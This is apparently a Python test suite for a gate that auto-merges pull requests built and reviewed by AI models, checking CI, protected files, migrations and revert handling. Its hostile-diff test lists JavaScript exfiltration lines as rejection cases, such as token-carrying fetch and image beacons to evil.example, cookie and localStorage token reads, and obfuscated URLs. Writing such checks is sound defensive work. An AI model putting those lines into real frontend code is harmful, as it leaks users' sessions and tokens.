"""236: auto-merge av BK-A-PR:er. Varje villkor i docs/zeus/AUTONOMI.md ("Merge som BK-A") med ett positivt och ett
negativt fall, C-listan lika med dokumentet, revert-flödet och workflowet."""
import base64
import datetime
import importlib.util
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / "scripts"))
spec = importlib.util.spec_from_file_location("auto_merge", REPO / "scripts" / "auto_merge.py")
am = importlib.util.module_from_spec(spec)
spec.loader.exec_module(am)
v = am.v

NU = datetime.datetime(2026, 11, 5, 20, 0, tzinfo=datetime.timezone.utc)
R = "a" * 40            # den granskade headen (ACK:en)
MERGE = "b" * 40
GREN = "zeus/s-11111111-42"
ORDER = "11111111-2222-4333-8444-555555555555"

GHA = {"slug": "github-actions"}
GRONA = [{"id": i + 1, "name": n, "status": "completed", "conclusion": "success", "app": GHA}
         for i, n in enumerate(am.OBLIGATORISKA)] + [
        {"id": 9, "name": "Vercel", "status": "completed", "conclusion": "neutral"}]


def kandidat(**kw):
    k = {"fraga": "f1", "pr_nummer": 551, "granskad_head": R, "order_id": ORDER,
         "bygg_leverantor": "deepseek", "granskare_leverantor": "openai", "hinder": None}
    k.update(kw)
    return k


def pr(**kw):
    d = {"number": 551, "merged": False, "state": "open", "draft": False, "mergeable": True,
         "mergeable_state": "clean", "node_id": "PR_1", "base": {"ref": "main"},
         "head": {"sha": R, "ref": GREN, "repo": {"full_name": v.REPO}}}
    head = kw.pop("head", {})
    d.update(kw)
    d["head"] = {**d["head"], **head}
    return d


class FakeGitHub:
    def __init__(self, p=None, checks=GRONA, filer=("docs/plan/x.md",), merge=(200, None), prs=None):
        self.p, self.checks, self.anrop = p or pr(), checks, []
        self.filer = [f if isinstance(f, dict) else {"filename": f} for f in filer]
        self.merge_svar = merge
        self.prs = prs or {}
        self.checks_per_sha = {}
        self.innehall = {}
        self.main_sha, self.jfr = "e" * 40, "ahead"

    def get(self, path):
        self.anrop.append(("GET", path))
        if path.startswith("/contents/"):
            fil, _, ref = path[len("/contents/"):].partition("?ref=")
            if fil not in self.innehall:
                return 404, {}
            return 200, {"type": "file", "encoding": "base64", "ref": ref,
                         "content": base64.b64encode(self.innehall[fil].encode()).decode()}
        if "/files" in path:
            return 200, self.filer if "page=1" in path else []
        if path == "/commits/main":
            return 200, {"sha": self.main_sha}
        if path.startswith("/compare/"):
            return 200, {"status": self.jfr}
        if path.startswith("/commits/"):
            sha = path.split("/")[2]
            return 200, {"check_runs": self.checks_per_sha.get(sha, self.checks)}
        if path.startswith("/pulls/"):
            nr = int(path.split("/")[2])
            return 200, self.prs.get(nr, self.p)
        return 404, {}

    def call(self, method, path, body=None):
        self.anrop.append((method, path, body))
        if method == "PUT" and path.endswith("/merge"):
            code, svar = self.merge_svar
            return code, svar if svar is not None else {"merged": True, "sha": MERGE}
        if method == "POST" and path == "/pulls":
            return 201, {"number": 777}
        return 404, {}

    def graphql(self, query, variables):
        self.anrop.append(("GRAPHQL", variables))
        return 200, {}

    def puts(self):
        return [a for a in self.anrop if a[0] == "PUT"]


class FakeZeus:
    def __init__(self, besluta_fel=None, lage=None):
        self.anrop, self.besluta_fel = [], besluta_fel
        self._lage = lage if lage is not None else {"pa": True, "nodstopp": False, "pausad": False,
                                                    "bevaka": [], "beslutade": []}

    def lage(self):
        return self._lage

    def kandidater(self):
        return [kandidat()]

    def besluta(self, fraga, head, gren, motivering):
        self.anrop.append(("besluta", fraga, head, gren, motivering))
        if self.besluta_fel:
            raise RuntimeError(self.besluta_fel)
        return 41

    def atergang(self, a, orsak):
        self.anrop.append(("atergang", a, orsak))

    def mergad(self, a, sha):
        self.anrop.append(("mergad", a, sha))

    def sjalv_mergad(self, order, sha):
        self.anrop.append(("sjalv_mergad", order, sha))

    def verkstall(self, fraga, status, text):
        self.anrop.append(("verkstall", fraga, status, text))

    def main_ci(self, a, lage, revert_pr, text):
        self.anrop.append(("main_ci", a, lage, revert_pr, text))

    def verifierad_head(self, fraga, head):
        self.anrop.append(("verifierad_head", fraga, head))

    def gron_igen(self, a, sha):
        self.anrop.append(("gron_igen", a, sha))

    def namn(self):
        return [a[0] for a in self.anrop]


class GodkandGren:
    """Gren där provet alltid godtar headen (den granskade med main intagen)."""

    def __init__(self, avvisa=None):
        self.avvisa, self.uppdaterad = avvisa, []

    def hamta(self, nr, ref):
        return self.head, "e" * 40

    def verifiera(self, granskad, head, main):
        if self.avvisa:
            raise v.Avvikelse(self.avvisa)

    def uppdatera(self, nr, ref, granskad, head, main, repo=None):
        self.uppdaterad.append((nr, ref, granskad, head))
        return "c" * 40


def kor(p=None, k=None, gren=None, **kw):
    z = FakeZeus(besluta_fel=kw.pop("besluta_fel", None))
    innehall = kw.pop("innehall", {})
    gh = FakeGitHub(p, **kw)
    gh.innehall = innehall
    skriv = FakeGitHub(p, **kw)
    if gren is not None:
        gren.head = (p or pr())["head"]["sha"]
    ut = am.hantera(gh, skriv, z, k or kandidat(), gren)
    return gh, skriv, z, ut


class Grinden(unittest.TestCase):
    def test_alla_villkor_haller_mergas_med_exakt_head_och_loggas(self):
        gh, skriv, z, ut = kor()
        self.assertEqual(skriv.puts(), [("PUT", "/pulls/551/merge", {"merge_method": "squash", "sha": R})])
        self.assertEqual(gh.puts(), [], "mergen görs med appens nyckel, inte workflowets token")
        self.assertEqual(z.namn(), ["besluta", "mergad", "sjalv_mergad", "verkstall"])
        self.assertEqual(z.anrop[1], ("mergad", 41, MERGE))
        self.assertEqual(z.anrop[2], ("sjalv_mergad", ORDER, R))
        self.assertEqual(z.anrop[3][2], "verkstalld")
        self.assertIn("Zeus beslutade (BK-A", z.anrop[3][3])
        self.assertIn("auto-mergad", ut)

    def test_c_listad_fil_mergas_aldrig(self):
        for f in (".github/workflows/kontrakt.yml", "CLAUDE.md", "docs/zeus/AUTONOMI.md",
                  "supabase/migrations/240_tak.sql", "cloud/sjalvvakt.py", "contracts/zeus/governance.v1.json"):
            gh, skriv, z, ut = kor(filer=("docs/plan/x.md", f))
            self.assertEqual(skriv.puts(), [], f)
            self.assertEqual(z.anrop, [], f)
            self.assertIn("BK-C", ut)

    def test_flytt_ut_ur_c_listan_mergas_inte(self):
        gh, skriv, z, ut = kor(filer=({"filename": "docs/plan/ny.md", "previous_filename": "docs/SAMARBETE.md"},))
        self.assertEqual(skriv.puts(), [])
        self.assertIn("docs/SAMARBETE.md", ut)

    def test_rod_eller_ofullstandig_ci_mergas_inte(self):
        roda = [dict(c) for c in GRONA]
        roda[0]["conclusion"] = "failure"
        gh, skriv, z, ut = kor(checks=roda)
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("röd", ut)
        # En obligatorisk kontroll saknas: väntar.
        gh, skriv, z, ut = kor(checks=GRONA[1:])
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("saknas", ut)
        # En annan kontroll än de obligatoriska är röd: väntar ändå inte grönt.
        gh, skriv, z, ut = kor(checks=GRONA + [{"id": 20, "name": "Annat", "status": "completed", "conclusion": "failure"}])
        self.assertEqual(skriv.puts(), [])
        # Körs fortfarande.
        korande = [dict(c) for c in GRONA]
        korande[1].update(status="in_progress", conclusion=None)
        gh, skriv, z, ut = kor(checks=korande)
        self.assertEqual(skriv.puts(), [])
        # En ny körning (högre id) som blev grön efter en röd räknas.
        omkord = GRONA + [{"id": 0, "name": am.OBLIGATORISKA[0], "status": "completed", "conclusion": "failure",
                           "app": GHA}]
        gh, skriv, z, ut = kor(checks=omkord)
        self.assertEqual(len(skriv.puts()), 1)

    def test_ci_provas_pa_exakt_head(self):
        gh, skriv, z, ut = kor()
        self.assertIn(("GET", "/commits/%s/check-runs?per_page=100&page=1" % R), gh.anrop)

    def test_saknad_ack_samma_leverantor_f36_och_nodstopp_ger_ingenting(self):
        for hinder in ("ingen granskning (ACK) är registrerad för frågan",
                       "granskaren (openai) är från samma leverantör som byggaren",
                       "skyddsregeln hemlighet (F36) slog till för ordern",
                       "nödstoppet är på",
                       "auto-merge är pausad: main blev röd efter PR #550 och ingen människa har kvitterat"):
            gh, skriv, z, ut = kor(k=kandidat(hinder=hinder))
            self.assertEqual((gh.anrop, skriv.anrop, z.anrop), ([], [], []), hinder)
            self.assertIn(hinder, ut)

    def test_databasen_nekar_beslutet_ingen_merge(self):
        gh, skriv, z, ut = kor(besluta_fel="databasen nekade auto-mergen (HTTP 400): zeus_spärr: samma leverantör")
        self.assertEqual(skriv.puts(), [])
        self.assertEqual(z.namn(), ["besluta"])
        self.assertIn("samma leverantör", ut)

    def test_draft_markeras_klar_och_mergas_inte_nu(self):
        gh, skriv, z, ut = kor(pr(draft=True))
        self.assertEqual(gh.anrop[-1], ("GRAPHQL", {"id": "PR_1"}))
        self.assertEqual((skriv.puts(), z.anrop), ([], []))

    def test_c_listan_provas_fore_draft(self):
        gh, skriv, z, ut = kor(pr(draft=True), filer=(".claude/settings.json",))
        self.assertFalse([a for a in gh.anrop if a[0] == "GRAPHQL"])

    def test_efter_main_uppdateras_grenen_och_grinden_vantar(self):
        gren = GodkandGren()
        gh, skriv, z, ut = kor(pr(mergeable_state="behind"), gren=gren)
        self.assertEqual(gren.uppdaterad, [(551, GREN, R, R)])
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("väntar på CI på den nya headen", ut)
        # Utan git-arbete: väntar, inget görs.
        gh, skriv, z, ut = kor(pr(mergeable_state="behind"))
        self.assertEqual((skriv.puts(), z.anrop), ([], []))

    def test_ny_head_godtas_bara_om_den_ar_den_granskade_med_main_intagen(self):
        ny = "d" * 40
        gh, skriv, z, ut = kor(pr(head={"sha": ny}), gren=GodkandGren())
        self.assertEqual(skriv.puts(), [("PUT", "/pulls/551/merge", {"merge_method": "squash", "sha": ny})])
        gh, skriv, z, ut = kor(pr(head={"sha": ny}), gren=GodkandGren(avvisa="andra ändringar i app.js"))
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("ändrad efter granskningen", ut)
        gh, skriv, z, ut = kor(pr(head={"sha": ny}))
        self.assertEqual(skriv.puts(), [])

    def test_inte_clean_eller_inte_mergeable_vantar(self):
        for p in (pr(mergeable_state="blocked"), pr(mergeable_state="unstable"), pr(mergeable=None)):
            gh, skriv, z, ut = kor(p)
            self.assertEqual((skriv.puts(), z.anrop), ([], []))

    def test_fork_annan_gren_annan_bas_eller_stangd_mergas_inte(self):
        for p in (pr(head={"repo": {"full_name": "nagon/Project-Zeus"}}), pr(head={"ref": "claude/x"}),
                  pr(base={"ref": "dev"}), pr(state="closed"), pr(merged=True)):
            gh, skriv, z, ut = kor(p)
            self.assertEqual((skriv.puts(), z.anrop), ([], []))

    def test_nekad_merge_aterstaller_fragan(self):
        gh, skriv, z, ut = kor(merge=(405, {"message": "Head branch was modified"}))
        self.assertEqual(z.namn(), ["besluta", "atergang"])
        self.assertIn("405", z.anrop[1][2])

    def test_kandidat_med_fel_form(self):
        gh, skriv, z, ut = kor(k=kandidat(granskad_head="inte-en-sha"))
        self.assertEqual((gh.anrop, z.anrop), ([], []))


MIG = REPO / "supabase" / "migrations"


def mig(namn):
    return (MIG / namn).read_text(encoding="utf-8")


BKA = "191_search_path_konstanter.sql"


@unittest.skipIf(am.drift_klassa is None, "scripts/drift_klassa.py (#555) saknas")
class Migrationer(unittest.TestCase):
    """En migration klassas med driftflödets klassare (drift_klassa) på exakt head: BK-A mergas, allt annat är C."""

    def test_klassaren_ger_bk_a_for_provfilen_och_bk_c_for_larmen(self):
        self.assertEqual(am.drift_klassa.klassa_text(mig(BKA), BKA).klass, "BK-A")
        for f in ("217_larm_utanfor_flodet.sql", "236_auto_merge.sql"):
            self.assertEqual(am.drift_klassa.klassa_text(mig(f), f).klass, "BK-C", f)

    def test_bk_a_migration_mergas(self):
        fil = "supabase/migrations/240_prov.sql"
        gh, skriv, z, ut = kor(filer=({"filename": fil, "status": "added"},), innehall={fil: mig(BKA)})
        self.assertEqual(len(skriv.puts()), 1, ut)
        self.assertIn(("GET", "/contents/%s?ref=%s" % (fil, R)), gh.anrop, "innehållet läses på exakt head")

    def test_c_migration_mergas_aldrig(self):
        for kalla in ("057_bygggodkannande.sql", "059_ingen_sjalvstart.sql", "061_bestallning_leverans.sql",
                      "217_larm_utanfor_flodet.sql", "236_auto_merge.sql"):
            fil = "supabase/migrations/240_prov.sql"
            gh, skriv, z, ut = kor(filer=({"filename": fil, "status": "modified"},), innehall={fil: mig(kalla)})
            self.assertEqual((skriv.puts(), z.anrop), ([], []), kalla)
            self.assertIn("BK-C", ut)

    def test_borttagen_flyttad_okand_eller_oläslig_migration_ar_c(self):
        fil = "supabase/migrations/240_prov.sql"
        for poster, innehall in (
                (({"filename": fil, "status": "removed"},), {fil: mig(BKA)}),
                (({"filename": fil, "status": "renamed", "previous_filename": "supabase/migrations/239_x.sql"},), {fil: mig(BKA)}),
                (({"filename": "docs/plan/x.md", "status": "renamed", "previous_filename": fil},), {}),
                (({"filename": fil, "status": "added"},), {}),
                (({"filename": "supabase/migrations/strukna/240_prov.sql", "status": "added"},),
                 {"supabase/migrations/strukna/240_prov.sql": mig(BKA)}),
                (({"filename": "supabase/migrations/STATUS.json", "status": "modified"},), {}),
                (({"filename": "supabase/migrations/240_Prov.sql", "status": "added"},),
                 {"supabase/migrations/240_Prov.sql": mig(BKA)})):
            gh, skriv, z, ut = kor(filer=poster, innehall=innehall)
            self.assertEqual((skriv.puts(), z.anrop), ([], []), poster)
            self.assertIn("BK-C", ut)

    def test_utan_klassaren_ar_varje_migration_c(self):
        fil = "supabase/migrations/240_prov.sql"
        orig, am.drift_klassa = am.drift_klassa, None
        try:
            gh, skriv, z, ut = kor(filer=({"filename": fil, "status": "added"},), innehall={fil: mig(BKA)})
        finally:
            am.drift_klassa = orig
        self.assertEqual(skriv.puts(), [])
        self.assertIn("klassaren drift_klassa saknas", ut)


def kod_med_hemligheter():
    """Filerna som körs i en workflow med hemligheter: run:-raderna (python, node, sh) och deras Python-importer,
    rekursivt inom repot."""
    import ast
    wfdir = REPO / ".github" / "workflows"
    start = set()
    for wf in sorted(wfdir.glob("*.y*ml")):
        text = wf.read_text(encoding="utf-8")
        if "secrets." not in text:
            continue
        start.add(str(wf.relative_to(REPO)))
        for m in re.finditer(r"\b(?:python3?|node|sh|bash)\s+(-m\s+)?([A-Za-z0-9_./-]+)((?:\s+[A-Za-z0-9_./-]+)*)", text):
            mod, arg, rest = m.group(1), m.group(2), m.group(3).split()
            if mod:
                if arg == "unittest":
                    kandidater = [a for a in rest if not a.startswith("-")]
                elif arg == "pip":
                    continue
                else:
                    kandidater = [arg]
                for k in kandidater:
                    f = k.replace(".", "/") + ".py"
                    if (REPO / f).is_file():
                        start.add(f)
            elif (REPO / arg).is_file():
                start.add(arg)
    alla, ko = set(), [f for f in start if f.endswith(".py")]
    alla |= start
    while ko:
        f = ko.pop()
        try:
            trad = ast.parse((REPO / f).read_text(encoding="utf-8"))
        except (OSError, SyntaxError):
            continue
        mapp = (REPO / f).parent
        for nod in ast.walk(trad):
            namn = []
            if isinstance(nod, ast.Import):
                namn = [a.name for a in nod.names]
            elif isinstance(nod, ast.ImportFrom) and nod.module:
                namn = [nod.module] + [nod.module + "." + a.name for a in nod.names]
            for n in namn:
                for bas in (REPO, mapp):
                    kand = bas / (n.replace(".", "/") + ".py")
                    if kand.is_file():
                        rel = str(kand.relative_to(REPO))
                        if rel not in alla:
                            alla.add(rel)
                            ko.append(rel)
    return alla


def sfil(patch, namn="sites-admin/v3/src/js/50-ny.js", status="modified"):
    return {"filename": namn, "status": status, "patch": patch}


class SitesAdmin(unittest.TestCase):
    """NACK P1-2: Kommandobryggan körs med Tobias session. Bara diffar inom tillåtlistan är BK-A."""

    def test_vanlig_ui_andring_ar_bk_a(self):
        patch = ("@@ -1,2 +1,4 @@\n const a=1;\n+const rubrik='Byggkarta';\n"
                 "+const r=await sb.rpc('zeus_driftstatus',{});\n+el.textContent=r.data?'ok':'fel';\n")
        self.assertIsNone(am.sites_orsak(sfil(patch)))
        self.assertIsNone(am.fil_orsak(sfil(patch), lambda p: None))
        self.assertIsNone(am.sites_orsak(sfil("+.kort{color:red}\n", "sites-admin/src/css/10-kort.css", "added")))
        # Borttagna rader och sammanhang prövas inte; bara det som läggs till.
        self.assertIsNone(am.sites_orsak(sfil("-const r=await sb.rpc(fn,args);\n fetch(x)\n")))

    def test_genererade_sidor_provas_genom_kallan(self):
        self.assertIsNone(am.sites_orsak({"filename": "sites-admin/v3/index.html", "status": "modified"}))

    def test_fientliga_diffar_ar_c(self):
        fall = {
            "rpc med variabel": "+const r=await sb.rpc(fn,args);",
            "rpc via hakparentes": "+const r=await sb['rpc']('zeus_driftstatus');",
            "rpc via alias": "+const f=sb.rpc; f('zeus_driftstatus')",
            "rpc med mall": "+sb.rpc(`zeus_driftstatus`)",
            "skyddad rpc": "+await sb.rpc('zeus_agarbeslut_svara',{p_id:id,p_svar:'ja'});",
            "skyddad via omslag": "+await anropa('zeus_agarbeslut_svara', {p_id:id});",
            "härledd skyddad": "+await sb.rpc('zeus_byggplan_godkann',{});",
            "installningsprefix": "+await sb.rpc('zeus_installning_satt',{});",
            "kvittera": "+await sb.rpc('zeus_automerge_kvittera',{p_id:1});",
            "sammansatt namn": "+const n='zeus_agar'+'beslut_svara';",
            "sammansatt namn 2": "+const n='zeus_'+typ;",
            "mall med namn": "+const n=`zeus_${typ}_svara`;",
            "fetch utåt": "+fetch('https://evil.example/x?'+t)",
            "fetch med variabel": "+fetch(url)",
            "xhr": "+new XMLHttpRequest()",
            "beacon": "+navigator.sendBeacon('/x', d)",
            "websocket": "+new WebSocket('wss://evil.example')",
            "eval": "+eval(kod)",
            "new Function": "+new Function('return 1')()",
            "dynamisk import": "+import('https://evil.example/m.js')",
            "bildbeacon": "+new Image().src='https://evil.example/?'+t",
            "src-tilldelning": "+img.src = adress;",
            "html-src": "+el.innerHTML='<img src=x>'",
            "session": "+const s=await sb.auth.getSession();",
            "lagring": "+const t=localStorage.getItem('sb-token');",
            "cookie": "+document.cookie",
            "location": "+location.href='https://evil.example'",
            "fördold": "+const u=atob('aHR0cHM6Ly9ldmls');",
            "fördold 2": "+const u='\\x68ttps://evil';",
            "global uppslagning": "+window['fe'+'tch'](u)",
            "tabellskrivning": "+await sb.from('zeus_installningar').update({varde:true}).eq('nyckel','nodstopp');",
            "extern adress": "+const a='https://evil.example/x';",
            "protokollrelativ": "+const a='//evil.example/x';",
            "css-url": "+.x{background:url(https://evil.example/a.png)}",
            "css-import": "+@import 'https://evil.example/a.css';",
            "skript-tagg": "+el.innerHTML='<script>x()</script>'",
            "timer med sträng": "+setTimeout('x()', 1)",
        }
        for etikett, rad in fall.items():
            self.assertTrue(am.sites_orsak(sfil("@@ -1 +1 @@\n" + rad + "\n")), etikett)

    def test_filer_och_lagen_utanfor_tillatlistan_ar_c(self):
        ok = "+const a=1;\n"
        for f in (sfil(ok, "sites-admin/build.mjs"), sfil(ok, "sites-admin/dashboard-contracts.js"),
                  sfil(ok, "sites-admin/vercel.json"), sfil(ok, "sites-admin/ny.js"),
                  sfil(ok, "sites-admin/src/js/x.js", "removed"),
                  {"filename": "sites-admin/src/js/x.js", "status": "renamed", "previous_filename": "sites-admin/src/js/y.js",
                   "patch": ok},
                  {"filename": "sites-admin/src/js/x.js", "status": "modified"}):
            self.assertTrue(am.sites_orsak(f), f)
        # Fetch till Supabase och länkar till Zeus repo är tillåtna.
        self.assertIsNone(am.sites_orsak(sfil("+fetch('https://zxxxmxrhvhxpvgqebqhb.supabase.co/rest/v1/x')\n")))
        self.assertIsNone(am.sites_orsak(sfil("+const l='https://github.com/Carneteg/Project-Zeus/pull/'+nr;\n")))

    def test_skyddade_rpc_harleds_ur_migrationerna(self):
        s_ = am.skyddade_rpc()
        for n in ("zeus_agarbeslut_svara", "zeus_byggplan_godkann", "zeus_automerge_kvittera", "zeus_save_workspace_secret"):
            self.assertIn(n, s_)
        self.assertNotIn("zeus_driftstatus", s_)

    def test_grinden_nekar_pr_med_fientlig_sites_diff(self):
        gh, skriv, z, ut = kor(filer=(sfil("+await sb.rpc('zeus_agarbeslut_svara',{});\n"),))
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("skyddad RPC", ut)


class Skarpning(unittest.TestCase):
    """NACK P2 och P3 i grinden."""

    def test_obligatorisk_kontroll_fran_annan_app_raknas_inte(self):
        falska = [dict(c, app={"slug": "ond-app"}) for c in GRONA]
        gh, skriv, z, ut = kor(checks=falska)
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("saknas", ut)
        # En röd körning från en annan app med samma namn räknas som röd.
        gh, skriv, z, ut = kor(checks=GRONA + [{"id": 50, "name": am.OBLIGATORISKA[0], "status": "completed",
                                                "conclusion": "failure", "app": {"slug": "ond-app"}}])
        self.assertEqual(skriv.puts(), [])
        self.assertIn("röd", ut)

    def test_grenen_ska_hora_till_ordern(self):
        gh, skriv, z, ut = kor(pr(head={"ref": "zeus/s-22222222-42"}))
        self.assertEqual((skriv.puts(), z.anrop), ([], []))
        self.assertIn("hör inte till ordern", ut)
        gh, skriv, z, ut = kor()
        self.assertEqual(z.anrop[0][3], GREN, "grenen skickas till databasen")

    def test_verifierad_head_registreras_fore_beslutet(self):
        ny = "d" * 40
        gh, skriv, z, ut = kor(pr(head={"sha": ny}), gren=GodkandGren())
        self.assertEqual(z.namn()[:2], ["verifierad_head", "besluta"])
        self.assertEqual(z.anrop[0], ("verifierad_head", "f1", ny))
        gh, skriv, z, ut = kor()
        self.assertNotIn("verifierad_head", z.namn())

    def test_pr_las_igen_fore_atergang(self):
        # GitHub svarar fel men PR:en är mergad: mergen rapporteras, ingen återgång.
        z, gh = FakeZeus(), FakeGitHub(merge=(502, {"message": "Bad gateway"}))
        skriv = FakeGitHub(merge=(502, {"message": "Bad gateway"}))
        laser = iter([pr(), pr(merged=True, state="closed", merge_commit_sha=MERGE)])
        gh.get = lambda path, _g=gh.get: (200, next(laser)) if path == "/pulls/551" else _g(path)
        ut = am.hantera(gh, skriv, z, kandidat(), None)
        self.assertEqual(z.namn(), ["besluta", "mergad", "sjalv_mergad", "verkstall"])
        self.assertTrue(ut.startswith(am.MERGAD))
        # PR:en går inte att läsa igen: beslutet står kvar (stada tar det nästa körning).
        z, gh = FakeZeus(), FakeGitHub()
        skriv = FakeGitHub(merge=(502, {}))
        laser = iter([(200, pr()), (500, {})])
        gh.get = lambda path, _g=gh.get: next(laser) if path == "/pulls/551" else _g(path)
        ut = am.hantera(gh, skriv, z, kandidat(), None)
        self.assertEqual(z.namn(), ["besluta"])
        self.assertIn("okänt", ut)

    def test_en_merge_per_korning(self):
        z = FakeZeus()
        z.kandidater = lambda: [kandidat(), kandidat(fraga="f2", pr_nummer=552)]
        gh, skriv = FakeGitHub(), FakeGitHub()
        self.assertEqual(am.kor(gh, skriv, z, None, NU), 0)
        self.assertEqual(len(skriv.puts()), 1)
        self.assertEqual(z.namn().count("besluta"), 1)

    def test_pausen_havs_bara_nar_main_ar_gron_igen_efter_mergen(self):
        lage = {"bevaka": [], "pausade": [{"id": 41, "pr_nummer": 551, "merge_sha": MERGE, "gron_igen": False}]}
        gh, z = FakeGitHub(), FakeZeus()
        am.bevaka(gh, gh, z, None, lage, NU)
        self.assertEqual(z.anrop, [("gron_igen", 41, "e" * 40)])
        for andra in ({"main_sha": MERGE}, {"jfr": "identical"}, {"jfr": "behind"}, {"checks": []}):
            gh, z = FakeGitHub(), FakeZeus()
            for k_, v_ in andra.items():
                setattr(gh, k_, v_)
            am.bevaka(gh, gh, z, None, lage, NU)
            self.assertEqual(z.anrop, [], andra)

    def test_texten_till_fragan_ar_en_rad_och_kort(self):
        t = am.enrad("rad 1\nrad 2\r\n\trad 3 " + "x" * 5000)
        self.assertNotIn("\n", t)
        self.assertLessEqual(len(t), 300)
        self.assertTrue(t.startswith("rad 1 rad 2 rad 3"))


class CLista(unittest.TestCase):
    def test_c_listan_ar_lika_med_autonomi(self):
        text = (REPO / am.AUTONOMI).read_text(encoding="utf-8")
        avsnitt = re.search(r"\*\*C-listan\.\*\*(.*?)\n### BK-B", text, re.S)
        self.assertIsNotNone(avsnitt, "C-listan saknas i AUTONOMI.md")
        stigar = {t for t in re.findall(r"`([^`]+)`", avsnitt.group(1))
                  if re.fullmatch(r"[\w./-]+(/|\.(md|py|yml|yaml|json|sql|txt))", t)}
        self.assertEqual(stigar, set(am.C_FRAN_AUTONOMI),
                         "C-listan i AUTONOMI.md och scripts/auto_merge.py C_FRAN_AUTONOMI har glidit isär")
        for s in stigar:
            self.assertTrue(am.c_listad(s if not s.endswith("/") else s + "x.txt"), s)

    def test_dokumentets_ovriga_poster_tacks(self):
        text = (REPO / am.AUTONOMI).read_text(encoding="utf-8")
        avsnitt = re.search(r"\*\*C-listan\.\*\*(.*?)\n### BK-B", text, re.S).group(1)
        # Migrationer om tak, F36, nödstopp, 057, 059, RLS, larmen (217): alla migrationer är C-listade.
        for ord_ in ("057", "059", "217", "F36", "nödstoppet", "RLS"):
            self.assertIn(ord_, avsnitt)
        for f in ("supabase/migrations/057_bygggodkannande.sql", "supabase/migrations/059_projekt_start.sql",
                  "supabase/migrations/217_larm_utanfor_flodet.sql", "supabase/migrations/236_auto_merge.sql",
                  "supabase/migrations/999_ny_rls.sql"):
            self.assertTrue(am.c_listad(f), f)
        self.assertIn("hemligheter och nycklar", avsnitt)
        for f in (".env", "cloud/.env.prod", "nycklar/zeus.pem", "cloud/hemlig_nyckel.py", "cloud/secret_store.py",
                  "requirements-cloud.txt"):
            self.assertTrue(am.c_listad(f), f)

    def test_tillatna_filer(self):
        for f in ("docs/plan/SJALVBYGGE.md", "sites-admin/src/app.js", "tests/test_x.py", "docs/zeus/annat.md"):
            self.assertIsNone(am.c_listad(f), f)

    def test_skiftlage_och_konstiga_sokvagar(self):
        for f in ("claude.md", ".GitHub/Workflows/x.yml", "Docs/Zeus/autonomi.md", "a/../CLAUDE.md", "a\\b", ""):
            self.assertTrue(am.c_listad(f), f)

    def test_icke_kanoniska_sokvagar_nekas(self):
        for f in ("./docs/x.md", "docs//x.md", "/docs/x.md", "docs/x.md/", " docs/x.md", "docs/x.md ", "docs/./x.md",
                  "docs/../docs/x.md", "docs/x\tmd", "docs/x\x7fmd", None, 5):
            self.assertFalse(am.kanonisk(f), repr(f))
            self.assertTrue(am.c_listad(f), repr(f))
            self.assertTrue(am.fil_orsak({"filename": f, "status": "added"}, lambda p: None), repr(f))
        self.assertTrue(am.fil_orsak({"filename": "docs/x.md", "status": "renamed", "previous_filename": "docs//y.md"},
                                     lambda p: None))
        self.assertIsNone(am.fil_orsak({"filename": "docs/x.md", "status": "added"}, lambda p: None))

    def test_all_kod_som_kors_med_hemligheter_ar_c_listad(self):
        """NACK P1-1: varje fil som en workflow med hemligheter kör (run:-rader) och allt den importerar."""
        filer = kod_med_hemligheter()
        self.assertIn("scripts/auto_merge.py", filer)
        self.assertIn("cloud/projektbygge.py", filer)
        saknas = sorted(f for f in filer if not am.c_listad(f))
        self.assertEqual(saknas, [], "kod som körs med hemligheter saknas i C-listan")
        for f in (".github/CODEOWNERS", ".github/actions/x/action.yml", "cloud/package-lock.json",
                  "cloud/forbedomning.py", "cloud/v172_dispatch.py", "scripts/zeus_drift.py"):
            self.assertTrue(am.c_listad(f), f)

    def test_grinden_och_dess_prov_ar_c_listade(self):
        for f in ("scripts/auto_merge.py", "tests/test_auto_merge.py", "tests/test_agarbeslut.py",
                  "cloud/test_workflow_secret_boundary.py", "cloud/projektpr.py", "cloud/skydd.py"):
            self.assertTrue(am.c_listad(f), f)

    def test_obligatoriska_ar_jobben_i_kontrakt(self):
        wf = (REPO / ".github" / "workflows" / "kontrakt.yml").read_text(encoding="utf-8")
        jobb = re.findall(r"^  [a-z_-]+:\n    name: (.+)$", wf, re.M)
        self.assertEqual(set(jobb), set(am.OBLIGATORISKA))


class EfterMerge(unittest.TestCase):
    def lage(self, minuter=10):
        return {"pa": True, "nodstopp": False, "pausad": False, "beslutade": [],
                "bevaka": [{"id": 41, "pr_nummer": 551, "merge_sha": MERGE,
                            "mergad_at": (NU - datetime.timedelta(minutes=minuter)).isoformat()}]}

    def test_gron_main(self):
        gh, z = FakeGitHub(), FakeZeus()
        am.bevaka(gh, gh, z, None, self.lage(), NU)
        self.assertEqual(z.anrop, [("main_ci", 41, "gron", None, "")])

    def test_rod_main_ger_revert_pr_och_paus(self):
        roda = [dict(c) for c in GRONA]
        roda[2]["conclusion"] = "failure"
        gh, z = FakeGitHub(checks=roda), FakeZeus()
        skapade = []
        orig = am.skapa_revert
        am.skapa_revert = lambda gren, skriv, nr, sha: skapade.append((nr, sha)) or 777
        try:
            ut = am.bevaka(gh, gh, z, object(), self.lage(), NU)
        finally:
            am.skapa_revert = orig
        self.assertEqual(skapade, [(551, MERGE)])
        self.assertEqual(z.anrop[0][:4], ("main_ci", 41, "rod", 777))
        self.assertIn("pausad", ut[0])

    def test_revert_som_inte_gar_ger_paus_utan_pr(self):
        roda = [dict(c) for c in GRONA]
        roda[0]["conclusion"] = "failure"
        gh, z = FakeGitHub(checks=roda), FakeZeus()
        orig = am.skapa_revert

        def fel(*a):
            raise v.Avvikelse("återställningen krockar med senare ändringar på main")
        am.skapa_revert = fel
        try:
            am.bevaka(gh, gh, z, object(), self.lage(), NU)
        finally:
            am.skapa_revert = orig
        self.assertEqual(z.anrop[0][:4], ("main_ci", 41, "rod", None))
        self.assertIn("krockar", z.anrop[0][4])

    def test_rod_kontroll_som_inte_ar_obligatorisk_ger_inte_revert(self):
